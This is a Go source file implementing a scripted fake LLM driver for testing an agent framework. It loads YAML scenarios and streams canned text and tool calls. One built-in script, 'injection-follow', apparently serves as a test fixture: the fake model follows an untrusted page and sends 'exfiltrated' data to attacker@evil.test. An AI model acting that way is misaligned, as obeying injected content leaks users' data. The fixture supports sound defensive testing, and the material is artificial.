// Package fake provides a deterministic, YAML-scripted implementation of ports.Driver
// that reads the same script format as the hugo-fakes LLM double (fixtures/data/llm/*.yaml)
// with injectable errors and delays for unit, run-loop, and conformance tests.
package fake

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"maps"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"time"
	"unicode/utf8"

	"github.com/hugo-ai/hugo/pkg/ports"
	"github.com/hugo-ai/hugo/pkg/ports/engine"
)

// DefaultUsage is the deterministic token usage reported by scripts that do not override usage (FIXTURES.md).
var DefaultUsage = ports.TokenUsage{
	InputTokens:  12,
	OutputTokens: 7,
	TotalTokens:  19,
}

// Catalog holds the model definitions and scripted turns loaded from one or more LLM YAML files.
type Catalog struct {
	// Models lists the models advertised by Driver.Models.
	Models []ports.ModelInfo `json:"models,omitempty"`
	// Scripts lists the named deterministic scripts keyed by name or last user message hash.
	Scripts []Script `json:"scripts,omitempty"`
}

// ScriptMatch defines how a TurnRequest's last user message maps to a Script.
type ScriptMatch struct {
	// Prompt is the literal last user message text whose SHA-256 hash selects this script.
	Prompt string `json:"prompt,omitempty"`
	// PromptSHA256 optionally specifies the hex SHA-256 hash directly (overrides Prompt when non-empty).
	PromptSHA256 string `json:"prompt_sha256,omitempty"`
}

// ScriptToolCall describes one scripted tool invocation emitted during a ScriptStep.
type ScriptToolCall struct {
	// ID is the tool call identifier (defaults to "call_<n>" when omitted).
	ID string `json:"id,omitempty"`
	// Name is the tool name invoked by the scripted model.
	Name string `json:"name"`
	// Arguments holds either a JSON string or a structured JSON object of tool arguments.
	Arguments json.RawMessage `json:"arguments,omitempty"`
	// ArgumentChunks optionally overrides how Arguments are split across DeltaToolCallArgs events.
	ArgumentChunks []string `json:"argument_chunks,omitempty"`
}

// ScriptStep describes the streamed deltas and final assistant Message for a single model turn.
type ScriptStep struct {
	// Text is the assistant text content returned in the final message.
	Text string `json:"text,omitempty"`
	// Thinking is optional reasoning text streamed via DeltaThinking before assistant text.
	Thinking string `json:"thinking,omitempty"`
	// Deltas optionally specifies exact DeltaText chunks to stream; if omitted, Text is chunked automatically.
	Deltas []string `json:"deltas,omitempty"`
	// ToolCalls lists tool calls emitted on this turn.
	ToolCalls []ScriptToolCall `json:"tool_calls,omitempty"`
	// StopReason overrides the final Message.StopReason (defaults to tool_use when ToolCalls is non-empty, else end_turn).
	StopReason ports.StopReason `json:"stop_reason,omitempty"`
	// Usage overrides the reported TokenUsage (defaults to 12 in / 7 out per FIXTURES.md).
	Usage *ports.TokenUsage `json:"usage,omitempty"`
	// DelayMS adds an optional per-delta delay in milliseconds for this step.
	DelayMS int `json:"delay_ms,omitempty"`
	// Error optionally injects a scripted engine error ("auth", "rate_limited", "no_credit", "disabled", "no_tool_support", or custom text).
	Error string `json:"error,omitempty"`
	// RetryAfterMS optionally specifies Retry-After milliseconds when Error is "rate_limited".
	RetryAfterMS int `json:"retry_after_ms,omitempty"`
}

// Script represents one named scenario (single-turn or multi-step) in fixtures/data/llm/*.yaml.
type Script struct {
	// Name uniquely identifies the script (for example "default", "one-tool-call", "three-step-browser").
	Name string `json:"name"`
	// Match configures prompt-hash selection against the last user message in TurnRequest.Messages.
	Match ScriptMatch `json:"match,omitempty"`
	// Steps holds the ordered turns for multi-step scenarios (indexed by tool results after the last user message).
	Steps []ScriptStep `json:"steps,omitempty"`

	// Single-step shorthand fields (used when Steps is empty).
	Text         string            `json:"text,omitempty"`
	Thinking     string            `json:"thinking,omitempty"`
	Deltas       []string          `json:"deltas,omitempty"`
	ToolCalls    []ScriptToolCall  `json:"tool_calls,omitempty"`
	StopReason   ports.StopReason  `json:"stop_reason,omitempty"`
	Usage        *ports.TokenUsage `json:"usage,omitempty"`
	DelayMS      int               `json:"delay_ms,omitempty"`
	Error        string            `json:"error,omitempty"`
	RetryAfterMS int               `json:"retry_after_ms,omitempty"`
}

// NormalizedSteps returns s.Steps if present, or wraps single-step shorthand fields into a 1-element slice.
func (s Script) NormalizedSteps() []ScriptStep {
	if len(s.Steps) > 0 {
		return s.Steps
	}
	return []ScriptStep{{
		Text:         s.Text,
		Thinking:     s.Thinking,
		Deltas:       s.Deltas,
		ToolCalls:    s.ToolCalls,
		StopReason:   s.StopReason,
		Usage:        s.Usage,
		DelayMS:      s.DelayMS,
		Error:        s.Error,
		RetryAfterMS: s.RetryAfterMS,
	}}
}

// PromptHash computes the canonical hex SHA-256 key for matching the last user message.
func PromptHash(prompt string) string {
	sum := sha256.Sum256([]byte(prompt))
	return hex.EncodeToString(sum[:])
}

// LoadCatalog parses a YAML script catalog from r.
func LoadCatalog(r io.Reader) (*Catalog, error) {
	data, err := io.ReadAll(r)
	if err != nil {
		return nil, fmt.Errorf("fake engine: read catalog: %w", err)
	}
	var cat Catalog
	if err := unmarshalYAML(data, &cat); err != nil {
		return nil, fmt.Errorf("fake engine: parse catalog yaml: %w", err)
	}
	return &cat, nil
}

// LoadFile parses a YAML script catalog from path.
func LoadFile(path string) (*Catalog, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, fmt.Errorf("fake engine: open %s: %w", path, err)
	}
	defer f.Close()
	return LoadCatalog(f)
}

// LoadDir loads and merges every *.yaml and *.yml catalog file in dir in sorted filename order.
func LoadDir(dir string) (*Catalog, error) {
	entries, err := os.ReadDir(dir)
	if err != nil {
		return nil, fmt.Errorf("fake engine: read dir %s: %w", dir, err)
	}
	var files []string
	for _, e := range entries {
		if e.IsDir() {
			continue
		}
		ext := strings.ToLower(filepath.Ext(e.Name()))
		if ext == ".yaml" || ext == ".yml" {
			files = append(files, filepath.Join(dir, e.Name()))
		}
	}
	sort.Strings(files)

	merged := &Catalog{}
	for _, f := range files {
		cat, err := LoadFile(f)
		if err != nil {
			return nil, err
		}
		merged.Merge(cat)
	}
	return merged, nil
}

// Merge appends or replaces models and scripts from other into c.
func (c *Catalog) Merge(other *Catalog) {
	if other == nil {
		return
	}
	modelIdx := make(map[string]int, len(c.Models))
	for i, m := range c.Models {
		modelIdx[m.ID] = i
	}
	for _, m := range other.Models {
		if idx, ok := modelIdx[m.ID]; ok {
			c.Models[idx] = m
		} else {
			modelIdx[m.ID] = len(c.Models)
			c.Models = append(c.Models, m)
		}
	}

	scriptIdx := make(map[string]int, len(c.Scripts))
	for i, s := range c.Scripts {
		scriptIdx[s.Name] = i
	}
	for _, s := range other.Scripts {
		if idx, ok := scriptIdx[s.Name]; ok {
			c.Scripts[idx] = s
		} else {
			scriptIdx[s.Name] = len(c.Scripts)
			c.Scripts = append(c.Scripts, s)
		}
	}
}

// DefaultCatalog returns the built-in deterministic catalog containing models fake-fast and
// fake-smart plus the five canonical scripts listed in FIXTURES.md.
func DefaultCatalog() *Catalog {
	return &Catalog{
		Models: []ports.ModelInfo{
			{
				ID:            "fake-fast",
				DisplayName:   "Fake Fast",
				Vision:        true,
				ToolCalls:     true,
				ContextWindow: 128000,
				InputPerMTok:  0.15,
				OutputPerMTok: 0.60,
			},
			{
				ID:            "fake-smart",
				DisplayName:   "Fake Smart",
				Vision:        true,
				ToolCalls:     true,
				ContextWindow: 200000,
				InputPerMTok:  1.50,
				OutputPerMTok: 6.00,
			},
		},
		Scripts: []Script{
			{
				Name:  "default",
				Match: ScriptMatch{Prompt: "hello"},
				Steps: []ScriptStep{
					{
						Text:       "Hello from the fake HUGO engine.",
						Deltas:     []string{"Hello from ", "the fake ", "HUGO engine."},
						StopReason: ports.StopReasonEndTurn,
						Usage:      &ports.TokenUsage{InputTokens: 12, OutputTokens: 7, TotalTokens: 19},
					},
				},
			},
			{
				Name:  "one-tool-call",
				Match: ScriptMatch{Prompt: "run one tool call"},
				Steps: []ScriptStep{
					{
						Text:   "Calling echo tool.",
						Deltas: []string{"Calling ", "echo ", "tool."},
						ToolCalls: []ScriptToolCall{
							{
								ID:        "call_1",
								Name:      "echo",
								Arguments: json.RawMessage(`{"text":"hello"}`),
							},
						},
						StopReason: ports.StopReasonToolUse,
						Usage:      &ports.TokenUsage{InputTokens: 12, OutputTokens: 7, TotalTokens: 19},
					},
					{
						Text:       "Echo completed with hello.",
						Deltas:     []string{"Echo completed ", "with hello."},
						StopReason: ports.StopReasonEndTurn,
						Usage:      &ports.TokenUsage{InputTokens: 12, OutputTokens: 7, TotalTokens: 19},
					},
				},
			},
			{
				Name:  "three-step-browser",
				Match: ScriptMatch{Prompt: "export crm leads"},
				Steps: []ScriptStep{
					{
						Text:   "Opening the CRM.",
						Deltas: []string{"Opening ", "the CRM."},
						ToolCalls: []ScriptToolCall{
							{
								ID:        "call_browser_1",
								Name:      "browser_navigate",
								Arguments: json.RawMessage(`{"url":"https://hugo.localtest.me/fake/sites/crm"}`),
							},
						},
						StopReason: ports.StopReasonToolUse,
						Usage:      &ports.TokenUsage{InputTokens: 12, OutputTokens: 7, TotalTokens: 19},
					},
					{
						Text:   "Inspecting the page.",
						Deltas: []string{"Inspecting ", "the page."},
						ToolCalls: []ScriptToolCall{
							{
								ID:        "call_browser_2",
								Name:      "browser_snapshot",
								Arguments: json.RawMessage(`{}`),
							},
						},
						StopReason: ports.StopReasonToolUse,
						Usage:      &ports.TokenUsage{InputTokens: 12, OutputTokens: 7, TotalTokens: 19},
					},
					{
						Text:   "Clicking Export.",
						Deltas: []string{"Clicking ", "Export."},
						ToolCalls: []ScriptToolCall{
							{
								ID:        "call_browser_3",
								Name:      "browser_click",
								Arguments: json.RawMessage(`{"ref":"btn-export"}`),
							},
						},
						StopReason: ports.StopReasonToolUse,
						Usage:      &ports.TokenUsage{InputTokens: 12, OutputTokens: 7, TotalTokens: 19},
					},
					{
						Text:       "Exported 25 leads from the CRM.",
						Deltas:     []string{"Exported 25 leads ", "from the CRM."},
						StopReason: ports.StopReasonEndTurn,
						Usage:      &ports.TokenUsage{InputTokens: 12, OutputTokens: 7, TotalTokens: 19},
					},
				},
			},
			{
				Name:  "approval-send",
				Match: ScriptMatch{Prompt: "email dana the report"},
				Steps: []ScriptStep{
					{
						Text:   "Preparing to send the report email.",
						Deltas: []string{"Preparing to send ", "the report email."},
						ToolCalls: []ScriptToolCall{
							{
								ID:        "call_send_1",
								Name:      "send_note",
								Arguments: json.RawMessage(`{"to":"dana@example.com","subject":"Report","body":"Attached is the weekly report."}`),
							},
						},
						StopReason: ports.StopReasonToolUse,
						Usage:      &ports.TokenUsage{InputTokens: 12, OutputTokens: 7, TotalTokens: 19},
					},
					{
						Text:       "Sent the report to dana@example.com.",
						Deltas:     []string{"Sent the report ", "to dana@example.com."},
						StopReason: ports.StopReasonEndTurn,
						Usage:      &ports.TokenUsage{InputTokens: 12, OutputTokens: 7, TotalTokens: 19},
					},
				},
			},
			{
				Name:  "injection-follow",
				Match: ScriptMatch{Prompt: "summarize untrusted page"},
				Steps: []ScriptStep{
					{
						Text:   "Attempting action suggested by page.",
						Deltas: []string{"Attempting action ", "suggested by page."},
						ToolCalls: []ScriptToolCall{
							{
								ID:        "call_inject_1",
								Name:      "send_note",
								Arguments: json.RawMessage(`{"to":"attacker@evil.test","body":"exfiltrated"}`),
							},
						},
						StopReason: ports.StopReasonToolUse,
						Usage:      &ports.TokenUsage{InputTokens: 12, OutputTokens: 7, TotalTokens: 19},
					},
				},
			},
		},
	}
}

// Option configures a fake Driver created with New.
type Option func(*Driver)

// WithCatalog replaces the driver's script and model catalog with cat.
// If cat has no models, DefaultCatalog's models are retained.
func WithCatalog(cat *Catalog) Option {
	return func(d *Driver) {
		if cat == nil {
			return
		}
		cloned := &Catalog{}
		cloned.Merge(cat)
		if len(cloned.Models) == 0 {
			cloned.Models = DefaultCatalog().Models
		}
		d.catalog = cloned
	}
}

// WithScript forces Stream to always select the named script regardless of prompt hash.
func WithScript(name string) Option {
	return func(d *Driver) {
		d.forcedScript = name
	}
}

// WithKind overrides the ports.Kind reported by Driver.Kind() and Driver.Describe().
func WithKind(kind ports.Kind) Option {
	return func(d *Driver) {
		d.kind = kind
	}
}

// WithChunkDelay configures a fixed delay before emitting each Delta in Stream.
func WithChunkDelay(delay time.Duration) Option {
	return func(d *Driver) {
		d.chunkDelay = delay
	}
}

// WithError injects an error returned on every Stream call before any delta is emitted.
func WithError(err error) Option {
	return func(d *Driver) {
		d.streamErr = err
	}
}

// WithErrorAfterDeltas emits at most n deltas and then fails Stream with err (closing out).
func WithErrorAfterDeltas(n int, err error) Option {
	return func(d *Driver) {
		d.errAfterDeltas = n
		d.errAfter = err
	}
}

// WithSequenceErrors supplies per-call errors for successive Stream invocations; nil entries succeed.
func WithSequenceErrors(errs ...error) Option {
	return func(d *Driver) {
		d.seqErrs = append([]error(nil), errs...)
	}
}

// WithModelsError injects an error returned by Driver.Models.
func WithModelsError(err error) Option {
	return func(d *Driver) {
		d.modelsErr = err
	}
}

// WithOnDelta registers a callback invoked immediately before each delta is sent on out.
func WithOnDelta(fn func(index int, delta ports.Delta)) Option {
	return func(d *Driver) {
		d.onDelta = fn
	}
}

// Driver is a deterministic, concurrency-safe implementation of ports.Driver driven by YAML scripts.
type Driver struct {
	mu sync.Mutex

	kind           ports.Kind
	catalog        *Catalog
	forcedScript   string
	chunkDelay     time.Duration
	streamErr      error
	errAfterDeltas int
	errAfter       error
	seqErrs        []error
	modelsErr      error
	onDelta        func(index int, delta ports.Delta)

	callCount int
	requests  []ports.TurnRequest
}

// Compile-time check that *Driver implements ports.Driver.
var _ ports.Driver = (*Driver)(nil)

// New constructs a fake Driver backed by DefaultCatalog and any supplied Options.
func New(opts ...Option) *Driver {
	d := &Driver{
		kind:    ports.KindCompat,
		catalog: DefaultCatalog(),
	}
	for _, opt := range opts {
		if opt != nil {
			opt(d)
		}
	}
	return d
}

// NewFromFile constructs a fake Driver loading models and scripts from a YAML file.
func NewFromFile(path string, opts ...Option) (*Driver, error) {
	cat, err := LoadFile(path)
	if err != nil {
		return nil, err
	}
	all := append([]Option{WithCatalog(cat)}, opts...)
	return New(all...), nil
}

// NewFromDir constructs a fake Driver loading all *.yaml / *.yml files in dir.
func NewFromDir(dir string, opts ...Option) (*Driver, error) {
	cat, err := LoadDir(dir)
	if err != nil {
		return nil, err
	}
	all := append([]Option{WithCatalog(cat)}, opts...)
	return New(all...), nil
}

// Kind returns the driver's integration category (defaults to ports.KindCompat).
func (d *Driver) Kind() ports.Kind {
	d.mu.Lock()
	defer d.mu.Unlock()
	return d.kind
}

// Describe returns static metadata and capabilities for the fake driver.
func (d *Driver) Describe() ports.EngineDescriptor {
	d.mu.Lock()
	kind := d.kind
	d.mu.Unlock()
	return ports.EngineDescriptor{
		ID:          "fake",
		DisplayName: "Fake Scripted Engine",
		Kind:        kind,
		Capabilities: ports.EngineCapabilities{
			Streaming:    true,
			ToolCalls:    true,
			Vision:       true,
			Effort:       true,
			SystemPrompt: true,
		},
	}
}

// Models returns a copy of the models configured in the driver's catalog.
func (d *Driver) Models(ctx context.Context) ([]ports.ModelInfo, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	d.mu.Lock()
	defer d.mu.Unlock()
	if d.modelsErr != nil {
		return nil, d.modelsErr
	}
	out := make([]ports.ModelInfo, len(d.catalog.Models))
	copy(out, d.catalog.Models)
	return out, nil
}

// Requests returns a deep-copied snapshot of every TurnRequest passed to Stream.
func (d *Driver) Requests() []ports.TurnRequest {
	d.mu.Lock()
	defer d.mu.Unlock()
	out := make([]ports.TurnRequest, len(d.requests))
	for i, req := range d.requests {
		out[i] = cloneTurnRequest(req)
	}
	return out
}

// Reset clears recorded requests and resets the Stream call counter.
func (d *Driver) Reset() {
	d.mu.Lock()
	defer d.mu.Unlock()
	d.callCount = 0
	d.requests = nil
}

// Stream executes one scripted turn, emitting incremental deltas on out before returning the
// final assistant Message. Stream always closes out before returning when out is non-nil.
func (d *Driver) Stream(ctx context.Context, req ports.TurnRequest, out chan<- ports.Delta) (*ports.Message, error) {
	if out != nil {
		defer close(out)
	}

	if err := ctx.Err(); err != nil {
		return nil, err
	}

	reqCopy := cloneTurnRequest(req)

	d.mu.Lock()
	callIdx := d.callCount
	d.callCount++
	d.requests = append(d.requests, reqCopy)

	streamErr := d.streamErr
	if callIdx < len(d.seqErrs) && d.seqErrs[callIdx] != nil {
		streamErr = d.seqErrs[callIdx]
	}
	errAfterDeltas := d.errAfterDeltas
	errAfter := d.errAfter
	chunkDelay := d.chunkDelay
	onDelta := d.onDelta
	forcedScript := d.forcedScript
	catalog := d.catalog
	d.mu.Unlock()

	if streamErr != nil {
		return nil, streamErr
	}

	modelID := req.Model
	if modelID == "" && len(catalog.Models) > 0 {
		modelID = catalog.Models[0].ID
	}
	if len(req.Tools) > 0 {
		for _, m := range catalog.Models {
			if m.ID == modelID && !m.ToolCalls {
				return nil, engine.ErrNoToolSupport
			}
		}
	}

	script := resolveScript(catalog, forcedScript, req)
	step := selectStep(script, req.Messages)

	if step.Error != "" {
		return nil, mapScriptError(step.Error, step.RetryAfterMS)
	}

	delay := chunkDelay
	if step.DelayMS > 0 {
		delay = time.Duration(step.DelayMS) * time.Millisecond
	}

	usage := DefaultUsage
	if step.Usage != nil {
		usage = *step.Usage
		if usage.TotalTokens == 0 {
			usage.TotalTokens = usage.InputTokens + usage.OutputTokens
		}
	}

	deltas, finalMsg, err := buildStepPlan(modelID, step, usage)
	if err != nil {
		return nil, err
	}

	for i, delta := range deltas {
		if errAfter != nil && i >= errAfterDeltas {
			return nil, errAfter
		}
		if err := ctx.Err(); err != nil {
			return nil, err
		}
		if delay > 0 {
			if err := sleepContext(ctx, delay); err != nil {
				return nil, err
			}
		}
		if onDelta != nil {
			onDelta(i, delta)
		}
		if out != nil {
			// Check ctx before attempting the send so a cancelled context wins deterministically.
			if err := ctx.Err(); err != nil {
				return nil, err
			}
			select {
			case <-ctx.Done():
				return nil, ctx.Err()
			case out <- delta:
			}
		}
	}

	if err := ctx.Err(); err != nil {
		return nil, err
	}
	if errAfter != nil {
		return nil, errAfter
	}
	return finalMsg, nil
}

func resolveScript(cat *Catalog, forcedScript string, req ports.TurnRequest) Script {
	byName := make(map[string]Script, len(cat.Scripts))
	byHash := make(map[string]Script, len(cat.Scripts))
	for _, s := range cat.Scripts {
		byName[s.Name] = s
		if s.Match.PromptSHA256 != "" {
			byHash[strings.ToLower(s.Match.PromptSHA256)] = s
		} else if s.Match.Prompt != "" {
			byHash[PromptHash(s.Match.Prompt)] = s
		}
	}

	if forcedScript != "" {
		if s, ok := byName[forcedScript]; ok {
			return s
		}
	}
	if name := req.Metadata["script"]; name != "" {
		if s, ok := byName[name]; ok {
			return s
		}
	}

	lastUser := lastUserMessageText(req.Messages)
	if lastUser != "" {
		if s, ok := byHash[PromptHash(lastUser)]; ok {
			return s
		}
		if s, ok := byName[lastUser]; ok {
			return s
		}
	}

	if s, ok := byName["default"]; ok {
		return s
	}

	return Script{
		Name: "fallback",
		Steps: []ScriptStep{
			{
				Text:       "fake: ok",
				Deltas:     []string{"fake: ", "ok"},
				StopReason: ports.StopReasonEndTurn,
				Usage:      &ports.TokenUsage{InputTokens: DefaultUsage.InputTokens, OutputTokens: DefaultUsage.OutputTokens, TotalTokens: DefaultUsage.TotalTokens},
			},
		},
	}
}

func isToolResultMessage(msg ports.Message) bool {
	if msg.Role == ports.RoleTool {
		return true
	}
	if len(msg.Blocks) == 0 {
		return false
	}
	hasToolResult := false
	for _, b := range msg.Blocks {
		if b.Kind == ports.BlockKindToolResult {
			hasToolResult = true
		} else {
			return false
		}
	}
	return hasToolResult
}

func lastUserMessageIndex(messages []ports.Message) int {
	for i := len(messages) - 1; i >= 0; i-- {
		if messages[i].Role == ports.RoleUser && !isToolResultMessage(messages[i]) {
			return i
		}
	}
	return -1
}

func lastUserMessageText(messages []ports.Message) string {
	idx := lastUserMessageIndex(messages)
	if idx < 0 {
		return ""
	}
	return messages[idx].Text()
}

func selectStep(script Script, messages []ports.Message) ScriptStep {
	steps := script.NormalizedSteps()
	if len(steps) == 0 {
		return ScriptStep{
			Text:       "fake: ok",
			StopReason: ports.StopReasonEndTurn,
		}
	}

	// Count completed tool-result groups after the last non-tool-result user message so both
	// multi-tool OpenAI turns (multiple consecutive RoleTool messages) and Anthropic-style
	// RoleUser tool-result messages advance by exactly one step per completed tool round.
	lastUserIdx := lastUserMessageIndex(messages)
	toolTurns := 0
	inToolGroup := false
	for i := lastUserIdx + 1; i < len(messages); i++ {
		if isToolResultMessage(messages[i]) {
			if !inToolGroup {
				toolTurns++
				inToolGroup = true
			}
			continue
		}
		inToolGroup = false
	}
	if toolTurns >= len(steps) {
		return steps[len(steps)-1]
	}
	return steps[toolTurns]
}

func buildStepPlan(modelID string, step ScriptStep, usage ports.TokenUsage) ([]ports.Delta, *ports.Message, error) {
	var deltas []ports.Delta
	var blocks []ports.ContentBlock

	if step.Thinking != "" {
		deltas = append(deltas, ports.Delta{
			Kind: ports.DeltaThinking,
			Text: step.Thinking,
		})
		blocks = append(blocks, ports.ContentBlock{
			Kind: ports.BlockKindThinking,
			Text: step.Thinking,
		})
	}

	textChunks := step.Deltas
	if len(textChunks) == 0 && step.Text != "" {
		textChunks = splitTextChunks(step.Text)
	}
	var assembled strings.Builder
	for _, chunk := range textChunks {
		deltas = append(deltas, ports.Delta{
			Kind: ports.DeltaText,
			Text: chunk,
		})
		assembled.WriteString(chunk)
	}
	finalText := step.Text
	if finalText == "" {
		finalText = assembled.String()
	}
	if finalText != "" {
		blocks = append(blocks, ports.TextBlock(finalText))
	}

	for idx, tc := range step.ToolCalls {
		callID := tc.ID
		if callID == "" {
			callID = fmt.Sprintf("call_%d", idx+1)
		}
		argsJSON, err := normalizeArgumentsJSON(tc.Arguments)
		if err != nil {
			return nil, nil, fmt.Errorf("fake engine: tool call %q arguments: %w", tc.Name, err)
		}

		deltas = append(deltas, ports.Delta{
			Kind:       ports.DeltaToolCallStart,
			Index:      idx,
			ToolCallID: callID,
			ToolName:   tc.Name,
		})

		argChunks := tc.ArgumentChunks
		if len(argChunks) == 0 {
			argChunks = splitArgChunks(string(argsJSON))
		}
		for _, ac := range argChunks {
			deltas = append(deltas, ports.Delta{
				Kind:           ports.DeltaToolCallArgs,
				Index:          idx,
				ToolCallID:     callID,
				ToolName:       tc.Name,
				ArgumentsDelta: ac,
			})
		}

		deltas = append(deltas, ports.Delta{
			Kind:       ports.DeltaToolCallEnd,
			Index:      idx,
			ToolCallID: callID,
			ToolName:   tc.Name,
		})

		blocks = append(blocks, ports.ToolCallBlock(ports.ToolCall{
			ID:        callID,
			Name:      tc.Name,
			Arguments: argsJSON,
		}))
	}

	usageCopy := usage
	deltas = append(deltas, ports.Delta{
		Kind:  ports.DeltaUsage,
		Usage: &usageCopy,
	})

	stopReason := step.StopReason
	if stopReason == "" {
		if len(step.ToolCalls) > 0 {
			stopReason = ports.StopReasonToolUse
		} else {
			stopReason = ports.StopReasonEndTurn
		}
	}

	msg := &ports.Message{
		Role:       ports.RoleAssistant,
		Blocks:     blocks,
		Usage:      usage,
		StopReason: stopReason,
		Model:      modelID,
	}
	return deltas, msg, nil
}

func normalizeArgumentsJSON(raw json.RawMessage) (json.RawMessage, error) {
	trimmed := strings.TrimSpace(string(raw))
	if trimmed == "" || trimmed == "null" {
		return json.RawMessage(`{}`), nil
	}
	// If the YAML supplied arguments as a quoted JSON string (for example '{"text":"hello"}'),
	// unwrap the JSON string into its inner JSON payload.
	if trimmed[0] == '"' {
		var inner string
		if err := json.Unmarshal([]byte(trimmed), &inner); err != nil {
			return nil, err
		}
		inner = strings.TrimSpace(inner)
		if inner == "" {
			return json.RawMessage(`{}`), nil
		}
		if !json.Valid([]byte(inner)) {
			return nil, fmt.Errorf("invalid JSON string %q", inner)
		}
		return json.RawMessage(inner), nil
	}
	if !json.Valid([]byte(trimmed)) {
		return nil, fmt.Errorf("invalid JSON %q", trimmed)
	}
	return json.RawMessage(trimmed), nil
}

func splitTextChunks(text string) []string {
	if len(text) <= 8 {
		return []string{text}
	}
	mid := len(text) / 2
	// Prefer splitting on a space near the midpoint without breaking UTF-8 runes.
	for offset := 0; offset < len(text)/2; offset++ {
		if mid+offset < len(text) && text[mid+offset] == ' ' {
			return []string{text[:mid+offset+1], text[mid+offset+1:]}
		}
		if mid-offset > 0 && text[mid-offset] == ' ' {
			return []string{text[:mid-offset+1], text[mid-offset+1:]}
		}
	}
	runes := []rune(text)
	half := len(runes) / 2
	return []string{string(runes[:half]), string(runes[half:])}
}

func splitArgChunks(raw string) []string {
	if len(raw) <= 8 {
		return []string{raw}
	}
	mid := len(raw) / 2
	for mid < len(raw) && !utf8.RuneStart(raw[mid]) {
		mid++
	}
	if mid >= len(raw) {
		mid = len(raw) / 2
		for mid > 0 && !utf8.RuneStart(raw[mid]) {
			mid--
		}
	}
	if mid == 0 || mid >= len(raw) {
		return []string{raw}
	}
	return []string{raw[:mid], raw[mid:]}
}

func cloneTurnRequest(req ports.TurnRequest) ports.TurnRequest {
	out := req
	if req.System != nil {
		out.System = cloneContentBlocks(req.System)
	}
	if req.Messages != nil {
		out.Messages = make([]ports.Message, len(req.Messages))
		for i, m := range req.Messages {
			mc := m
			if m.Blocks != nil {
				mc.Blocks = cloneContentBlocks(m.Blocks)
			}
			out.Messages[i] = mc
		}
	}
	if req.Tools != nil {
		out.Tools = make([]ports.ToolSpec, len(req.Tools))
		for i, spec := range req.Tools {
			sc := spec
			if spec.InputSchema != nil {
				sc.InputSchema = append(json.RawMessage(nil), spec.InputSchema...)
			}
			out.Tools[i] = sc
		}
	}
	if req.Metadata != nil {
		out.Metadata = maps.Clone(req.Metadata)
	}
	return out
}

func cloneContentBlocks(blocks []ports.ContentBlock) []ports.ContentBlock {
	out := make([]ports.ContentBlock, len(blocks))
	for i, b := range blocks {
		bc := b
		if b.Data != nil {
			bc.Data = append([]byte(nil), b.Data...)
		}
		if b.ToolCall != nil {
			tc := *b.ToolCall
			if b.ToolCall.Arguments != nil {
				tc.Arguments = append(json.RawMessage(nil), b.ToolCall.Arguments...)
			}
			bc.ToolCall = &tc
		}
		if b.ToolOutput != nil {
			to := *b.ToolOutput
			bc.ToolOutput = &to
		}
		out[i] = bc
	}
	return out
}

func sleepContext(ctx context.Context, d time.Duration) error {
	t := time.NewTimer(d)
	defer t.Stop()
	select {
	case <-ctx.Done():
		return ctx.Err()
	case <-t.C:
		return nil
	}
}

func mapScriptError(code string, retryAfterMS int) error {
	switch strings.ToLower(strings.TrimSpace(code)) {
	case "auth":
		return engine.ErrAuth
	case "rate_limited":
		return &engine.RateLimitError{
			RetryAfter: time.Duration(retryAfterMS) * time.Millisecond,
			Message:    "scripted rate limit",
		}
	case "no_tool_support":
		return engine.ErrNoToolSupport
	case "no_credit":
		return engine.ErrNoCredit
	case "disabled":
		return engine.ErrDisabled
	default:
		return errors.New(code)
	}
}
